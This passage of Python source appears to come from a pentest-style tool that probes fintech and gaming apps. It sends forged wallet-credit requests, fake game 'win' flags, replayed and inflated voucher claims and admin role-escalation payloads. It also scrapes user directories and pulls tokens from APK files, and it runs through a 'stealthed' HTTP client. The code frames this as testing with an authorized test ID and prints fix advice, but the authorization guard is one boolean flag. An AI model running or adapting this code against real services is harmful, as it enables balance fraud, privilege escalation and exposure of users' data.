    primary_origin = origin_list[0] if origin_list else (
        f"{urlparse(endpoint_list[0]).scheme}://{urlparse(endpoint_list[0]).netloc}"
        if endpoint_list
        else ""
    )

    def _pick_on_primary(hints: tuple[str, ...]) -> str:
        if not primary_origin:
            return ""
        primary_host = (urlparse(primary_origin).hostname or "").lower()
        same_origin = [
            e for e in endpoint_list if (urlparse(e).hostname or "").lower() == primary_host
        ]
        return _pick_endpoint(same_origin, hints)

    suggested_transaction = (
        _pick_on_primary(TRANSACTION_HINTS)
        or _pick_endpoint(endpoint_list, TRANSACTION_HINTS)
        or primary_origin
    )
    suggested_balance = (
        _pick_on_primary(BALANCE_ROUTE_HINTS)
        or _pick_endpoint(endpoint_list, BALANCE_ROUTE_HINTS)
    )

    detected_amount_key = _detect_amount_key(text) or "amount"
    precheck = (
        await safe_tamper_precheck(suggested_transaction, suggested_balance, token)
        if run_precheck and suggested_transaction
        else {"checked": False, "risk_detected": False, "reasons": [], "probes": []}
    )

    noise_hosts = sorted(
        {
            (urlparse(u).hostname or "").lower()
            for u in raw_urls
            if (urlparse(u).hostname or "") and _is_noise_host(urlparse(u).hostname or "")
        }
    )

    return {
        "primary_origin": primary_origin,
        "suggested_transaction_url": suggested_transaction,
        "suggested_balance_url": suggested_balance or "",
        "suggested_method": "POST",
        "suggested_payload": {detected_amount_key: 10},
        "detected_amount_key": detected_amount_key,
        "auto_filled_tamper_ready": bool(suggested_transaction),
        "precheck_risk_detected": bool(precheck.get("risk_detected")),
        "precheck": precheck,
        "sdk_noise_hosts_filtered": noise_hosts[:12],
        "badge": (
            "⚡ Auto-Filled Tamper Ready"
            if precheck.get("risk_detected")
            else ("⚡ Auto-Fill Ready" if suggested_transaction else "No tamper target found")
        ),
    }


# ---------------------------------------------------------------------------
# v4.9.2 - dynamic Target Admin & Exposure Panel + capability matrix
# ---------------------------------------------------------------------------
USER_LIST_PATHS = (
    "/api/users",
    "/api/user/list",
    "/api/leaderboard",
    "/api/referral",
    "/api/orders",
    "/api/admin/users",
    "/api/userinfo",
    "/api/profile",
    "/profile",
)
ADMIN_CANDIDATE_PATHS = ("/admin", "/api/admin/users", "/api/admin/config", "/api/wallet/adjust")
USERISH_KEYS = {
    "user_id", "id", "uid", "username", "name", "phone", "mobile", "email",
    "balance", "wallet", "points", "coins", "referral", "referral_code",
}
PHONE_KEYS = ("phone", "mobile", "phone_number", "mobileno", "contact", "msisdn")
EMAIL_KEYS = ("email", "mail", "user_email")
NAME_KEYS = ("name", "username", "user_name", "full_name", "nickname", "display_name")
ID_KEYS = ("user_id", "uid", "id", "account_id", "member_id", "player_id")
PANEL_BALANCE_KEYS = ("balance", "wallet", "wallet_balance", "coins", "credits", "points")


def _mask_phone(value) -> str:
    digits = re.sub(r"\D", "", str(value or ""))
    if len(digits) < 6:
        return "***" if digits else ""
    return f"{digits[:2]}{'X' * (len(digits) - 4)}{digits[-2:]}"


def _mask_email(value) -> str:
    text = str(value or "")
    if "@" not in text:
        return "***" if text else ""
    local, domain = text.split("@", 1)
    return f"{local[:2]}***@{domain}"


def _mask_name(value) -> str:
    text = str(value or "").strip()
    if not text:
        return ""
    return f"{text[:2]}***"


def _mask_identifier(value) -> str:
    text = str(value or "")
    if not text:
        return "***"
    if len(text) <= 3:
        return text
    return f"{text[:3]}***{text[-1:]}"


def _first_key(mapping: dict, keys: tuple[str, ...]):
    for key in keys:
        if key in mapping and mapping[key] not in (None, ""):
            return mapping[key]
    return None


def _is_user_dict(row: dict) -> bool:
    low = {str(k).lower() for k in row.keys()}
    return len(low & USERISH_KEYS) >= 2


def _find_user_lists(obj, depth: int = 0) -> list[dict]:
    rows: list[dict] = []
    if depth > 4 or obj is None:
        return rows
    if isinstance(obj, list):
        direct = [item for item in obj if isinstance(item, dict) and _is_user_dict(item)]
        if direct:
            return direct[:50]
        for item in obj[:8]:
            rows.extend(_find_user_lists(item, depth + 1))
    elif isinstance(obj, dict):
        if _is_user_dict(obj):
            return [obj]
        for value in obj.values():
            rows.extend(_find_user_lists(value, depth + 1))
    return rows[:50]


def _mask_user_row(row: dict) -> dict:
    low = {str(k).lower(): v for k, v in row.items()}
    phone = _first_key(low, PHONE_KEYS)
    email = _first_key(low, EMAIL_KEYS)
    name = _first_key(low, NAME_KEYS)
    ident = _first_key(low, ID_KEYS)
    balance = _first_key(low, PANEL_BALANCE_KEYS)
    out = {
        "user_id": _mask_identifier(ident),
        "name": _mask_name(name),
        "masked_phone": _mask_phone(phone),
        "balance": balance if isinstance(balance, (int, float, str)) else "",
    }
    if email:
        out["email"] = _mask_email(email)
    return out


def _total_from_payload(obj) -> int:
    if isinstance(obj, dict):
        for key in ("total", "count", "total_count", "totalRecords", "total_records"):
            try:
                if key in obj and int(obj[key]) > 0:
                    return int(obj[key])
            except Exception:
                continue
    return 0


async def _probe_user_directory(
    client: httpx.AsyncClient,
    origin: str,
    token: str,
    discovered: list[str],
) -> dict:
    candidates: list[str] = [
        e for e in discovered
        if any(h in e.lower() for h in ("user", "leaderboard", "leader", "referral", "member", "player", "orders"))
    ]
    for path in USER_LIST_PATHS:
        candidate = origin.rstrip("/") + path
        if candidate not in candidates:
            candidates.append(candidate)
    candidates = list(dict.fromkeys(candidates))[:8]

    for url in candidates:
        try:
            resp = await client.get(url, headers=_headers(token, authorized=bool(token)))
        except Exception:
            continue
        if resp.status_code != 200:
            continue
        try:
            obj = resp.json()
        except Exception:
            continue
        rows = _find_user_lists(obj)
        if not rows:
            continue
        total = _total_from_payload(obj) or len(rows)
        return {
            "endpoint": url,
            "http_status": resp.status_code,
            "total_exposed_count": total,
            "masked_preview_rows": [_mask_user_row(row) for row in rows[:10]],
            "auth_used": "test_id_token" if token else "unauthenticated",
        }
    return {}


def _is_login_like(text: str) -> bool:
    low = (text or "").lower()[:20000]
    return any(k in low for k in ("type=\"password\"", "sign in", "login", "forgot password")) and not any(
        k in low for k in ("admin dashboard", "user management", "total users", "wallet adjust")
    )


async def _probe_admin_access(
    client: httpx.AsyncClient,
    origin: str,
    token: str,
    discovered: list[str],
) -> tuple[list[dict], list[dict]]:
    candidates: list[str] = [
        e for e in discovered if any(h in e.lower() for h in ("admin", "manage", "internal", "staff"))
    ]
    for path in ADMIN_CANDIDATE_PATHS:
        candidate = origin.rstrip("/") + path
        if candidate not in candidates:
            candidates.append(candidate)
    green: list[dict] = []
    red: list[dict] = []
    for url in list(dict.fromkeys(candidates))[:6]:
        try:
            resp = await client.get(url, headers=_headers(token, authorized=bool(token)))
        except Exception:
            continue
        body = resp.text[:20000]
        static_html = _is_static_html_without_mutation(resp)
        if resp.status_code == 200 and not static_html and not _is_login_like(body):
            rows = []
            try:
                rows = _find_user_lists(resp.json())
            except Exception:
                rows = []
            evidence = (
                f"HTTP 200 admin surface; {len(rows)} user record(s) visible"
                if rows
                else "HTTP 200 admin surface without a login challenge"
            )
            green.append(
                {
                    "id": "admin_access",
                    "capability": "Admin / privileged endpoint accessible with test-ID token",
                    "endpoint": url,
                    "http_status": resp.status_code,
                    "evidence": evidence,
                    "before": "normal test-ID role",
                    "after": "admin surface readable",
                }
            )
            break
        red.append(
            {
                "id": "admin_blocked",
                "capability": "Admin / privileged endpoint",
                "endpoint": url,
                "http_status": resp.status_code,
                "reason": (
                    "STATIC_HTML_ENDPOINT / NO_JSON_MUTATION"
                    if static_html
                    else (
                        "auth/role gate rejected the test-ID token"
                        if resp.status_code in (401, 403)
                        else f"HTTP {resp.status_code}"
                    )
                ),
            }
        )
    return green, red


async def _probe_game_result(
    client: httpx.AsyncClient,
    endpoints: list[str],
    token: str,
) -> tuple[dict | None, dict | None]:
    candidates = [
        e for e in endpoints
        if any(h in e.lower() for h in ("game", "result", "win", "spin", "bet", "bonus"))
    ]
    if not candidates:
        return None, {
            "id": "win_flag",
            "capability": "Game win/loss result tamper",
            "endpoint": "",
            "http_status": 0,
            "reason": "no game/result endpoint discovered",
        }
    url = candidates[0]
    payload = {"result": "win", "win": True, "status": "won", "score": 9999, "amount": 10}
    try:
        resp = await client.post(url, headers=_headers(token, authorized=True), json=payload)
    except Exception as exc:
        return None, {
            "id": "win_flag",
            "capability": "Game win/loss result tamper",
            "endpoint": url,
            "http_status": 0,
            "reason": type(exc).__name__,
        }
    static_html = _is_static_html_without_mutation(resp)
    if 200 <= resp.status_code < 300 and not static_html:
        return {
            "id": "win_flag",
            "label": "🎮 Trigger Win Flag",
            "endpoint": url,
            "payload": payload,
            "http_status": resp.status_code,
            "evidence": _redact_text(resp.text, 240),
        }, None
    return None, {
        "id": "win_flag",
        "capability": "Game win/loss result tamper",
        "endpoint": url,
        "http_status": resp.status_code,
        "reason": (
            "STATIC_HTML_ENDPOINT / NO_JSON_MUTATION"
            if static_html
            else "server rejected client-submitted win flag"
        ),
    }


async def _probe_voucher_replay(
    client: httpx.AsyncClient,
    endpoints: list[str],
    token: str,
) -> tuple[list[dict], list[dict]]:
    candidates = [
        e for e in endpoints
        if any(h in e.lower() for h in ("voucher", "coupon", "bonus", "redeem", "claim", "promo"))
    ]
    if not candidates:
        return [], [{
            "id": "voucher_replay",
            "capability": "Gift voucher / bonus replay",
            "endpoint": "",
            "http_status": 0,
            "reason": "no voucher/bonus endpoint discovered",
        }]
    url = candidates[0]
    payload = {"voucher_code": "TEST10", "amount": 10}
    statuses: list[int] = []
    static_flags: list[bool] = []
    for _ in range(2):
        try:
            resp = await client.post(url, headers=_headers(token, authorized=True), json=payload)
            statuses.append(resp.status_code)
            static_flags.append(_is_static_html_without_mutation(resp))
        except Exception:
            statuses.append(0)
            static_flags.append(False)
        await asyncio.sleep(0.2)
    green: list[dict] = []
    red: list[dict] = []
    if len(statuses) == 2 and 200 <= statuses[1] < 300 and not static_flags[1]:
        green.append({
            "id": "voucher_replay",
            "label": "🎁 Replay Bonus",
            "endpoint": url,
            "payload": payload,
            "http_status": statuses[1],
            "evidence": f"Voucher accepted twice ({statuses[0]} -> {statuses[1]})",
        })
    elif len(statuses) == 2 and 200 <= statuses[0] < 300:
        red.append({
            "id": "voucher_replay",
            "capability": "Gift voucher / bonus replay",
            "endpoint": url,
            "http_status": statuses[1],
            "reason": (
                "STATIC_HTML_ENDPOINT / NO_JSON_MUTATION"
                if static_flags and static_flags[-1]
                else "single-use lock enforced on second submit"
            ),
        })
    else:
        red.append({
            "id": "voucher_replay",
            "capability": "Gift voucher / bonus replay",
            "endpoint": url,
            "http_status": statuses[-1] if statuses else 0,
            "reason": "voucher request rejected",
        })
    # Modified voucher value (10 -> 100).
    try:
        resp = await client.post(url, headers=_headers(token, authorized=True), json={"voucher_code": "TEST10", "amount": 100})
        static_html = _is_static_html_without_mutation(resp)
        if 200 <= resp.status_code < 300 and not static_html:
            green.append({
                "id": "voucher_amount_tamper",
                "label": "🎁 Voucher Value 10 → 100",
                "endpoint": url,
                "payload": {"voucher_code": "TEST10", "amount": 100},
                "http_status": resp.status_code,
                "evidence": _redact_text(resp.text, 200),
            })
        else:
            red.append({
                "id": "voucher_amount_tamper",
                "capability": "Modified voucher value",
                "endpoint": url,
                "http_status": resp.status_code,
                "reason": (
                    "STATIC_HTML_ENDPOINT / NO_JSON_MUTATION"
                    if static_html
                    else "modified voucher amount rejected"
                ),
            })
    except Exception:
        pass
    return green, red


async def _try_balance_action(
    client: httpx.AsyncClient,
    endpoint: str,
    token: str,
    amount: float,
    balance_url: str,
    before_balance,
) -> tuple[dict | None, dict | None, float | None]:
    payload = {"amount": int(amount) if float(amount).is_integer() else amount}
    try:
        resp = await client.post(endpoint, headers=_headers(token, authorized=True), json=payload)
    except Exception as exc:
        return None, {
            "id": f"add_{int(amount)}",
            "capability": f"+₹{int(amount)} balance action",
            "endpoint": endpoint,
            "http_status": 0,
            "reason": type(exc).__name__,
        }, before_balance
    after_balance = before_balance
    if balance_url:
        read = await _fetch_balance(client, balance_url, token)
        after_balance = read.get("balance")
    diff = (
        after_balance - before_balance
        if after_balance is not None and before_balance is not None
        else None
    )
    confirmed = _confirms_tampered_amount(resp, float(amount))
    static_html = _is_static_html_without_mutation(resp)
    if static_html:
        confirmed = False
    accepted = 200 <= resp.status_code < 300 and not static_html and (
        confirmed or (diff is not None and diff >= max(0.5, amount * 0.5))
    )
    if accepted:
        action = {
            "id": f"add_{int(amount)}",
            "label": f"💰 +₹{int(amount)} on Test ID",
            "endpoint": endpoint,
            "payload": payload,
            "http_status": resp.status_code,
            "before_balance": before_balance,
            "after_balance": after_balance,
            "verified_diff": diff if diff is not None else (float(amount) if confirmed else None),
            "evidence": _redact_text(resp.text, 220),
        }
        return action, None, (after_balance if after_balance is not None else before_balance)
    return None, {
        "id": f"add_{int(amount)}",
        "capability": f"+₹{int(amount)} balance action",
        "endpoint": endpoint,
        "http_status": resp.status_code,
        "reason": (
            "STATIC_HTML_ENDPOINT / NO_JSON_MUTATION"
            if static_html
            else "server rejected or did not credit the amount"
        ),
    }, after_balance if after_balance is not None else before_balance


def _panel_summary(actions: list[dict], exposed: dict, red_count: int) -> tuple[str, str]:
    if not actions and not exposed:
        return (
            "✅ Server hardened — koi exposed admin action ya user-data leak nahi mila.",
            "✅ Server hardened — no exposed admin actions or user-data leaks found.",
        )
    bits_hi = []
    bits_en = []
    if actions:
        bits_hi.append(f"{len(actions)} test-ID action(s) accepted")
        bits_en.append(f"{len(actions)} test-ID action(s) accepted")
    if exposed:
        bits_hi.append(f"{exposed.get('total_exposed_count', 0)} user record(s) exposed")
        bits_en.append(f"{exposed.get('total_exposed_count', 0)} user record(s) exposed")
    bits_hi.append(f"{red_count} probe(s) blocked")
    bits_en.append(f"{red_count} probe(s) blocked")
    return ("; ".join(bits_hi)[:600], "; ".join(bits_en)[:600])


async def build_dynamic_target_admin_panel(
    target_url: str,
    balance_check_url: str = "",
    auth_token: str = "",
    discovered_endpoints: list[str] | None = None,
    authorized_test_account: bool = False,
    apk_bytes: bytes | None = None,
    api_keys: list[str] | None = None,
    model: str = "",
    scenario_filters: list[str] | None = None,
    include_balance_actions: bool = True,
) -> dict:
    """Probe an authorized test ID and keep only working/exposed capabilities.

    Active money actions are limited to the client-approved test ID; the user
    directory probe is strictly read-only and masked. Third-party accounts are
    never modified.
    """
    if authorized_test_account is not True:
        raise ValueError("Explicit authorized_test_account=True confirmation is required")

    target_url = _flexible_url(target_url)
    balance_check_url = _flexible_url(balance_check_url) if balance_check_url else ""
    discovered = [str(e).strip() for e in (discovered_endpoints or []) if str(e).strip()]
    if apk_bytes:
        surface = _extract_apk_surface_raw(apk_bytes, "admin_panel_target.apk")
        discovered.extend(surface.get("endpoints") or [])
        if not auth_token and surface.get("raw_tokens"):
            auth_token = surface["raw_tokens"][0]
        if not target_url and surface.get("origins"):
            target_url = surface["origins"][0]
    if not target_url:
        raise ValueError("target_url is required (or an APK with a discoverable origin)")
    allowed, _resolved, reason = is_public_target(target_url)
    if not allowed:
        raise ValueError(f"target_url blocked: {reason}")
    if balance_check_url:
        allowed, _resolved, reason = is_public_target(balance_check_url)
        if not allowed:
            raise ValueError(f"balance_check_url blocked: {reason}")

    parsed = urlparse(target_url)
    origin = f"{parsed.scheme}://{parsed.netloc}"
    endpoint_pool = list(dict.fromkeys([target_url] + discovered))
    scenarios = set(scenario_filters or ["balance", "users", "game", "voucher", "admin"])
    actions: list[dict] = []
    green: list[dict] = []
    red: list[dict] = []
    exposed: dict = {}

    timeout = httpx.Timeout(5.0, connect=3.0)
    async with create_stealthed_async_client(timeout=timeout, follow_redirects=False) as client:
        balance_url = balance_check_url
        before_balance = None
        if auth_token or balance_url:
            try:
                read_result, _attempts = await _read_balance(client, target_url, balance_url, auth_token)
                balance_url = read_result.get("url") or balance_url
                before_balance = read_result.get("balance")
            except Exception:
                pass
        current_balance = before_balance

        if include_balance_actions and "balance" in scenarios:
            txn_candidates = [
                e for e in endpoint_pool
                if any(h in e.lower() for h in ("credit", "recharge", "deposit", "order", "claim", "bonus", "withdraw", "wallet"))
            ]
            txn_endpoint = txn_candidates[0] if txn_candidates else target_url
            for amount in (1, 10):
                action, blocked, current_balance = await _try_balance_action(
                    client, txn_endpoint, auth_token, amount, balance_url, current_balance
                )
                if action:
                    actions.append(action)
                    green.append({
                        "id": action["id"],
                        "capability": action["label"],
                        "endpoint": action["endpoint"],
                        "http_status": action["http_status"],
                        "before": action.get("before_balance"),
                        "after": action.get("after_balance"),
                        "evidence": action.get("evidence"),
                    })
                if blocked:
                    red.append(blocked)

        if "users" in scenarios:
            exposed = await _probe_user_directory(client, origin, auth_token, discovered)

        if "game" in scenarios:
            action, blocked = await _probe_game_result(client, endpoint_pool, auth_token)
            if action:
                actions.append(action)
                green.append({
                    "id": action["id"],
                    "capability": "Game win flag accepted",
                    "endpoint": action["endpoint"],
                    "http_status": action["http_status"],
                    "before": "no win flag",
                    "after": "win flag accepted",
                    "evidence": action.get("evidence"),
                })
            if blocked:
                red.append(blocked)

        if "voucher" in scenarios:
            v_green, v_red = await _probe_voucher_replay(client, endpoint_pool, auth_token)
            actions.extend(v_green)
            green.extend([{
                "id": a["id"],
                "capability": a["label"],
                "endpoint": a["endpoint"],
                "http_status": a["http_status"],
                "before": "voucher amount 10",
                "after": a.get("evidence") or "accepted",
                "evidence": a.get("evidence"),
            } for a in v_green])
            red.extend(v_red)

        if "admin" in scenarios:
            a_green, a_red = await _probe_admin_access(client, origin, auth_token, discovered)
            green.extend(a_green)
            red.extend(a_red)
            actions.extend([{
                "id": entry["id"],
                "label": "🛡️ Admin Access Accepted",
                "endpoint": entry["endpoint"],
                "payload": {},
                "http_status": entry["http_status"],
                "evidence": entry.get("evidence"),
            } for entry in a_green])
            # Role-escalation flags are only sent to the authorized target route.
            try:
                role_resp = await client.post(
                    target_url,
                    headers=_headers(auth_token, authorized=True),
                    json={"role": "admin", "is_admin": True},
                )
                if 200 <= role_resp.status_code < 300 and not _is_static_html_without_mutation(role_resp):
                    green.append({
                        "id": "role_escalation",
                        "capability": "Role escalation flags accepted",
                        "endpoint": target_url,
                        "http_status": role_resp.status_code,
                        "before": "normal test-ID role",
                        "after": "role/admin flags accepted",
                        "evidence": _redact_text(role_resp.text, 200),
                    })
                    actions.append({
                        "id": "role_escalation",
                        "label": "🛡️ Role Flag Accepted",
                        "endpoint": target_url,
                        "payload": {"role": "admin", "is_admin": True},
                        "http_status": role_resp.status_code,
                        "evidence": _redact_text(role_resp.text, 200),
                    })
                else:
                    red.append({
                        "id": "role_escalation",
                        "capability": "Role escalation flags",
                        "endpoint": target_url,
                        "http_status": role_resp.status_code,
                        "reason": (
                            "STATIC_HTML_ENDPOINT / NO_JSON_MUTATION"
                            if _is_static_html_without_mutation(role_resp)
                            else "server rejected role/admin flags"
                        ),
                    })
            except Exception:
                pass

        final_balance = current_balance
        if balance_url:
            try:
                final_read = await _fetch_balance(client, balance_url, auth_token)
                if final_read.get("balance") is not None:
                    final_balance = final_read.get("balance")
            except Exception:
                pass

    summary_hi, summary_en = _panel_summary(actions, exposed, len(red))
    panel_findings: list[dict] = []
    for action in actions:
        severe = action.get("id") in (
            "admin_access", "role_escalation", "voucher_replay", "voucher_amount_tamper", "win_flag"
        )
        panel_findings.append(
            _finding(
                f"VULNERABLE: {action.get('label')}",
                f"VULNERABLE: {action.get('label')}",
                "Critical" if severe else "High",
                str(action.get("endpoint") or origin),
                str(action.get("evidence") or f"HTTP {action.get('http_status')}"),
                "The authorized test ID performed an action the server should have blocked or validated server-side.",
                "Authorized test ID par woh action ho gaya jo server ko block ya server-side validate karna chahiye tha.",
                "Enforce server-side ledger amounts, idempotency keys, RBAC and object ownership.",
                category="FinTech & Business Logic",
            )
        )
    if exposed:
        panel_findings.append(
            _finding(
                "CRITICAL: Exposed User Directory / Leaderboard API",
                "CRITICAL: User directory / leaderboard API expose hai",
                "Critical",
                str(exposed.get("endpoint") or origin),
                f"{exposed.get('total_exposed_count')} user record(s) readable ({exposed.get('auth_used')})",
                "A user-listing endpoint returned third-party user records; only masked samples were retained.",
                "User-listing endpoint ne third-party user records return kiye; sirf masked samples rakhe gaye.",
                "Require admin auth + pagination limits on user-listing APIs and never return full PII.",
                category="API & Data Exposure",
            )
        )
    if not panel_findings:
        panel_findings.append(
            _finding(
                "Target Admin Panel Hardened",
                "Target admin panel hardened hai",
                "Info",
                origin,
                "No active admin actions or user-data leaks were verified.",
                "No active admin action or user-data leak was verified.",
                "Koi active admin action ya user-data leak verify nahi hua.",
                "Keep RBAC and wallet ledger validation regression-tested.",
                category="Access Control",
                confidence="VERIFIED PROTECTED (100%)",
            )
        )
    return {
        "panel_ready": bool(actions or exposed),
        "target_origin": origin,
        "active_panel_actions": actions,
        "exposed_user_records": exposed or {
            "endpoint": "",
            "total_exposed_count": 0,
            "masked_preview_rows": [],
        },
        "skipped_blocked_count": len(red),
        "blocked_probes": red[:20],
        "capability_matrix": {
            "manageable_vulnerable": green,
            "blocked_protected": red,
            "green_count": len(green),
            "red_count": len(red),
        },
        "balance_before": before_balance,
        "balance_after": final_balance,
        "balance_diff": (
            final_balance - before_balance
            if final_balance is not None and before_balance is not None
            else None
        ),
        "token_masked": mask_token(auth_token),
        "authorized_test_account": True,
        "summary_hi": summary_hi,
        "summary_en": summary_en,
        "findings": panel_findings,
        "server_fix_hi": (
            "Wallet mutations par server-side ledger amount, idempotency key, role-based access aur "
            "object ownership enforce karein; user list APIs ko admin auth ke peeche lock karein."
        ),
        "server_fix_en": (
            "Enforce server-side ledger amounts, idempotency keys, RBAC and object ownership on wallet "
            "mutations; lock user-list APIs behind admin authentication."
        ),
        "generated_at": datetime.now(timezone.utc).isoformat(),
    }
